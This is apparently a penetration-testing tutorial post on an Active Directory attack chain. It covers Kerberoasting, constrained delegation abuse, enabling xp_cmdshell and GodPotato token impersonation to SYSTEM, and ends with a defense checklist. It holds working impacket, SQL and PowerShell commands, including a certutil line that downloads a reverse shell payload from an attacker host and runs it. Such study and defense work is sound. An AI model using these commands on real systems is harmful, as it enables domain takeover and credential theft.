---
title: "AD Kerberos Chain Attacks — Taking Over the DC via Delegation Abuse and Token Impersonation"
description: "This post covers the AD attack chain that runs from an initial domain account through Kerberoasting, constrained delegation abuse, and SeImpersonate token impersonation to SYSTEM, along with the defenses."
tags:
  - OSCP
  - ActiveDirectory
  - Kerberos
  - Privilege Escalation
  - Pentesting
---

> [!summary] ⏱️ 5-Second Key Summary
> - **One-line analogy**: A 4-step chain attack where you walk in with a **low-level staff badge exposed on the internal bulletin board (the initial account)**, decode the **facilities team's shared key (Kerberoasting)**, use the **'executive proxy sign-off authority (constrained delegation)'** attached to that key to run commands on the DB server, and finally get your hands on the **master key to the building's central control room (`NT AUTHORITY\SYSTEM`)**.
> - **Core principle**: The classic AD penetration chain runs **`secure an initial domain account` → `steal a service account via Kerberoasting` → `impersonate an admin via constrained delegation (S4U2Self + S4U2Proxy)` → `escalate to local SYSTEM with xp_cmdshell + SeImpersonatePrivilege (Potato)`**.
> - **Key defenses**: Break the chain with **service account passwords of 25+ characters of complexity or a switch to gMSA + removing unnecessary delegation (`TRUSTED_TO_AUTH_FOR_DELEGATION`) + disabling `xp_cmdshell` and enforcing least privilege on service accounts**.

One of the most commonly repeated flows in Active Directory (AD) penetration is the chain **"weak initial credentials → steal a service account via Kerberoast → abuse that account's delegation privileges → service-level RCE → SYSTEM via token impersonation"**. The normal AD structure underneath each of these techniques was covered in [[AD Architecture Basics Before the Attack Chain - Kerberos, NTLM, DACL-ACE, GPO-SYSVOL and Domain Trusts|AD Architecture Basics Before the Attack Chain — Kerberos, NTLM, DACL/ACE, GPO/SYSVOL, and Domain Trusts]]; if you map out how these four pieces link up in order within a single environment, you can spot the chain much faster in the field.

*(Note: all commands below are generalized with placeholders (`<target>`, `<domain>`, `<user>`). Reproduce every technique only on labs you own or systems you are explicitly authorized to test. Walkthrough originals for specific courses/challenges (machine names, IPs, flags) are kept private per the provider's policy.)*

```mermaid
flowchart TD
    Step0["🔎 0. Internal support/help page leak<br/>Guess the username convention + weak initial password"] --> Step1["🔑 1. Secure a low-privilege domain account<br/>(impacket-getTGT / smbclient)"]
    Step1 -->|"Request a ticket for an SPN-registered account"| Step2["🎫 2. Kerberoasting succeeds<br/>Offline crack of the TGS hash ($krb5tgs$23$)"]
    Step2 -->|"Protocol Transition + constrained delegation check"| Step3["🎭 3. Constrained delegation abuse<br/>impacket-getST -impersonate administrator"]
    Step3 -->|"Admin-privilege SQL session → enable xp_cmdshell"| Step4["🐚 4. Get an OS shell as the service account<br/>whoami /priv → confirm SeImpersonatePrivilege"]
    Step4 -->|"Run GodPotato / PrintSpoofer"| Final["👑 NT AUTHORITY\SYSTEM<br/>(full domain takeover if the target server is the DC)"]
```

---

## The 4-step Kerberos attack chain at a glance

| Step | Attack technique | Input (preconditions) | Output (deliverables) | Key tools and commands |
|---|---|---|---|---|
| **Step 1** | **Secure an initial domain foothold** | Username convention exposed on web pages/documents + weak initial password (`accountname=password`, etc.) | A valid domain user TGT and SMB enumeration rights | `impacket-getTGT`, `impacket-smbclient` |
| **Step 2** | **Kerberoasting** | Any authenticated domain user session + a service account with an SPN registered | The service account's plaintext password | `impacket-GetUserSPNs`, `john` / `hashcat` |
| **Step 3** | **Constrained delegation (S4U) abuse** | `TRUSTED_TO_AUTH_FOR_DELEGATION` on the cracked service account + delegation configured for the target SPN | A service ticket (ST) that authenticates as `administrator` to the target service (e.g., MSSQL) | `impacket-findDelegation`, `impacket-getST`, `impacket-mssqlclient` |
| **Step 4** | **RCE and local token impersonation** | SQL admin session (`xp_cmdshell`) + `SeImpersonatePrivilege` on the OS service account | A **`NT AUTHORITY\SYSTEM`** shell on the host (or the DC) | `xp_cmdshell`, `GodPotato` / `PrintSpoofer` |

---

## 1. Username convention leaked from an internal notice/support page

**💡 One-line analogy**: This is like **a "sample new-hire badge" poster on the company lobby bulletin board that happens to show a real employee's badge-number convention and a hint at their initial password**.

### Core principle
- **OSINT and figuring out the username convention**: Internal IT support pages and help documents often post screenshots of example screens like "please collect and send us your information like this," and surprisingly often the real organization account names show up in those screenshots.
- **Securing an initial foothold**: From a single screenshot you get both **the organization's username generation rule (e.g., `initials+surname`)** and **real valid account names**. Test and support accounts in particular often have their password left identical to the username (`user:user`) or at the organization default, so they lead straight to a Kerberos TGT request.

### Command flow in practice
```bash
# 1. Try to request a Kerberos TGT with the guessed username (when password = username)
impacket-getTGT "<domain>/<user>:<user>" -dc-ip <target>
export KRB5CCNAME="$PWD/<user>.ccache"

# 2. Enumerate SMB shares with the issued ticket, no password re-entry (-k -no-pass)
impacket-smbclient -k -no-pass "<domain>/<user>@<target>"
```

Once you have the foothold, the first thing to do is walk through the share folders looking for clues to service account names (documents, scripts, config files).

![Example screenshot of an internal IT support page — real account names and email domain masked](/ko/OSCP/images/oscp-support-page-leak.png)

---

## 2. Kerberoasting — crack the service account's TGS offline

**💡 One-line analogy**: With just a staff badge you can pull a **"pass (TGS ticket)"** from any vending machine (service) in the building — and the ticket's coating is made of the vending machine manager's password, so you take it home and run your cipher-cracking machine on it all you want.

### Core principle
- **Why can an ordinary authenticated user request them?**: By Kerberos's normal design, as long as there is at least one account authenticated to the domain, you can request TGS (service ticket) issuance from the KDC for every service account that has an SPN (Service Principal Name) registered.
- **Why is offline cracking possible?**: The encrypted part of the issued TGS ticket is encrypted with **the service account's password hash (the NTLM hash `$krb5tgs$23$...` in the RC4-HMAC case, or the AES key)**. The attacker only needs the ticket, then can run wordlist cracking at millions of attempts per second on a local PC with no network connection, leaving no account lockout or extra failed-logon logs.
- **Why the success rate is high**: Unlike ordinary accounts that people log into every day, service accounts set up once often keep the same weak password for years because nobody wants to risk a service outage.

### Command flow in practice
```bash
# 1. Request TGS tickets in bulk for all user accounts with SPNs registered in the domain
impacket-GetUserSPNs "<domain>/<user>" -dc-host <dc-hostname> -dc-ip <target> -k -no-pass -request
# Save the printed hash ($krb5tgs$23$...) to tgs.txt

# 2. Crack offline with John the Ripper + rockyou.txt
john tgs.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

When a plaintext password comes out here, you request a new TGT with that service account and move to the next step.

![Cracking the Kerberoast TGS hash with john + rockyou.txt, the actual cracked password value masked](/ko/OSCP/images/oscp-kerberoast-crack.png)

---

## 3. Constrained delegation abuse — a service session impersonating an admin

**💡 One-line analogy**: The stolen service account carries **"a proxy delegation letter that lets you run errands to the vault (MSSQL) on behalf of the boss (`administrator`)"** — the stage where you trick the vault guard into opening the door by making it look like the boss came in person.

### Core principle
- **What constrained delegation does**: If the service account you secured via Kerberoast has constrained delegation set up for a specific service (e.g., `MSSQLSvc/<dc-hostname>`), you can request a **service ticket (ST) that impersonates any other user (including an admin)** — but only for that service.
- **Two preconditions you must check**:
  1. **The target SPN is registered (`msDS-AllowedToDelegateTo`)**: First check with `findDelegation.py` (Impacket), BloodHound, or PowerView (`Get-DomainUser -TrustedToAuth`) whether the cracked service account has delegation configured, and if so, which service (SPN) it targets.
  2. **Protocol Transition is enabled (`TRUSTED_TO_AUTH_FOR_DELEGATION`)**: For the attacker to impersonate any user with `-impersonate` without the admin's password (i.e., for the ticket obtained via `S4U2Self` to be `forwardable` so that `S4U2Proxy` succeeds in a chain), the **`TRUSTED_TO_AUTH_FOR_DELEGATION`** flag must also be set in that account's `UserAccountControl`. Without this condition, following the same commands verbatim will not reproduce the attack.
- **SQL authentication principal vs OS process principal (the key caveat)**:
  - When you connect to MSSQL with the delegated ticket, the **database login principal is recognized as `administrator` (sysadmin rights)**, so you can turn on `xp_cmdshell`.
  - But the **Windows OS process that `xp_cmdshell` actually spawns runs in the context of the 'service account' running the MSSQL daemon, not `administrator`** (always verify with `xp_cmdshell 'whoami'`!). Confusing this difference leaves you wondering why the admin folder (`C:\Users\Administrator`) doesn't open right away.

### Command flow in practice
```bash
# 1. Enumerate delegation-configured accounts, target SPNs, and Protocol Transition status in the domain
impacket-findDelegation "<domain>/<user>:<password>" -dc-ip <target>

# 2. Request a TGT for the cracked service account (optional check)
impacket-getTGT "<domain>/<svc_account>:<cracked_pw>" -dc-ip <target>
export KRB5CCNAME="$PWD/<svc_account>.ccache"

# 3. Via S4U2Self + S4U2Proxy, issue a service ticket (ST) for the target SPN impersonating administrator
impacket-getST -spn <service>/<dc-hostname> -impersonate administrator \
  "<domain>/<svc_account>:<cracked_pw>" -dc-ip <target>
export KRB5CCNAME="$PWD/administrator.ccache"

# 4. Connect to MSSQL with the issued admin-impersonation ticket
impacket-mssqlclient -k -no-pass "<domain>/administrator@<dc-hostname>"
```

![Running whoami after enabling xp_cmdshell — the SQL login is administrator but the actual OS whoami result comes out as the service account (domain name masked)](/ko/OSCP/images/oscp-delegation-whoami.png)

---

## 4. xp_cmdshell → SeImpersonatePrivilege → SYSTEM via the Potato family

**💡 One-line analogy**: The work foreman executing commands inside the vault room (the MSSQL OS service account) wears **"a special badge (`SeImpersonatePrivilege`) that can briefly borrow anyone's ID"** — the finishing move where you lure the building's top manager (`SYSTEM`) into the room, clone that ID, and take over the whole building.

### Core principle
- **Opening OS command execution with `xp_cmdshell`**: Since you are logged into MSSQL in an `administrator` (sysadmin) session, you turn on the `xp_cmdshell` option, which is off by default, to run host OS commands.
- **`SeImpersonatePrivilege` and Potato privilege escalation**: The shell spawned by `xp_cmdshell` runs with MSSQL service account rights, and Windows service accounts are often granted **`SeImpersonatePrivilege`** by default, which lets them impersonate client tokens. If this privilege is `Enabled`, you can use tools like **GodPotato, PrintSpoofer, and SweetPotato** to lure a local `NT AUTHORITY\SYSTEM` pipe/DCOM authentication and steal the highest-privilege token. (For the connection to credential pivoting, see [[Windows AD Penetration - Three Credential Pivoting and Privilege Escalation Techniques|Windows AD Penetration — Three Credential Pivoting and Privilege Escalation Techniques]])
- **SYSTEM on a DC = full domain takeover**: If the target server is the domain controller (DC) itself, the moment you obtain local `NT AUTHORITY\SYSTEM` both `NTDS.dit` extraction and DCSync become possible, which is equivalent to taking over the entire domain.

### Command flow in practice
```sql
-- [Inside the MSSQL session] Enable xp_cmdshell and check the current OS account's privileges
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami /priv';
-- Confirm SeImpersonatePrivilege: Enabled in the output
```

![Running whoami /priv in the shell spawned by xp_cmdshell, confirming SeImpersonatePrivilege is Enabled (target IP and log file name masked)](/ko/OSCP/images/oscp-seimpersonate.png)

```powershell
# [Run commands on the target host] Download the reverse shell payload and GodPotato from the attacker web server
certutil -urlcache -f http://<attacker-ip>/shell.exe C:\Windows\Temp\shell.exe
certutil -urlcache -f http://<attacker-ip>/GodPotato-NET4.exe GodPotato-NET4.exe

# Abuse SeImpersonatePrivilege via DCOM/RPC token impersonation → run a shell with SYSTEM privileges
.\GodPotato-NET4.exe -cmd "C:\Windows\Temp\shell.exe"
```

![GodPotato execution log — the moment the NT AUTHORITY\SYSTEM token is stolen via DCOM token impersonation (target IP in the top connection log masked)](/ko/OSCP/images/oscp-godpotato-system.png)

---

## 5. The full chain picture and per-step defense strategy

**💡 One-line analogy**: A chain linked by four rings **can still be stopped from reaching final domain takeover even if you cannot block all four perfectly — breaking just one middle ring solidly is enough**.

### How each step's output connects
```text
Internal help page information leak → Guess the username convention
        │  (Weak initial credentials such as accountname=password)
        ▼
[1] Obtain a low-privilege domain account
        │  (Kerberoasting)
        ▼
[2] Crack the service account's TGS → obtain the plaintext password
        │  (Constrained delegation abuse: S4U2Self + S4U2Proxy)
        ▼
[3] Service session impersonating administrator (OS rights are still the service account)
        │  (xp_cmdshell RCE)
        ▼
[4] Get the service account shell → confirm SeImpersonatePrivilege
        │  (Potato-family token impersonation)
        ▼
👑 NT AUTHORITY\SYSTEM
```

### Which ring to break, and how? (defense checklist)

| Blocking point | Concrete defense and hardening measures |
|---|---|
| **Steps 0–1 (initial intrusion)** | • Apply dummy data and masking so real account names don't appear in screenshots of internal help/support documents<br/>• Enforce initial account passwords that differ from the username and require an immediate change at first logon |
| **Step 2 (Kerberoasting)** | • Give service accounts with SPNs a **random, highly complex password of 25+ characters**, or switch to a **gMSA (Group Managed Service Account)** whose password AD rotates automatically<br/>• Force encryption to **AES256** instead of RC4 (`$krb5tgs$23$`) to drive up cracking computation cost dramatically |
| **Step 3 (delegation abuse)** | • Remove unnecessary constrained delegation and `TRUSTED_TO_AUTH_FOR_DELEGATION` (Protocol Transition); if delegation is needed, limit the scope minimally with RBCD<br/>• Put high-privilege accounts like `Administrator` into the **`Protected Users` security group**, or enable the **"Account is sensitive and cannot be delegated"** flag |
| **Step 4 (RCE and SYSTEM)** | • Permanently disable MSSQL `xp_cmdshell` if the business does not need it, and apply audit logging<br/>• Re-examine whether service accounts are granted `SeImpersonatePrivilege`, and separate server roles so general application/DB services don't run on domain controllers (DCs) alongside |

---

## References
- [Impacket (Fortra)](https://github.com/fortra/impacket)
- [GodPotato (BeichenDream)](https://github.com/BeichenDream/GodPotato)
- [Kerberoasting — hacktricks](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/kerberoast)
- [Constrained delegation abuse — hacktricks](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/constrained-delegation)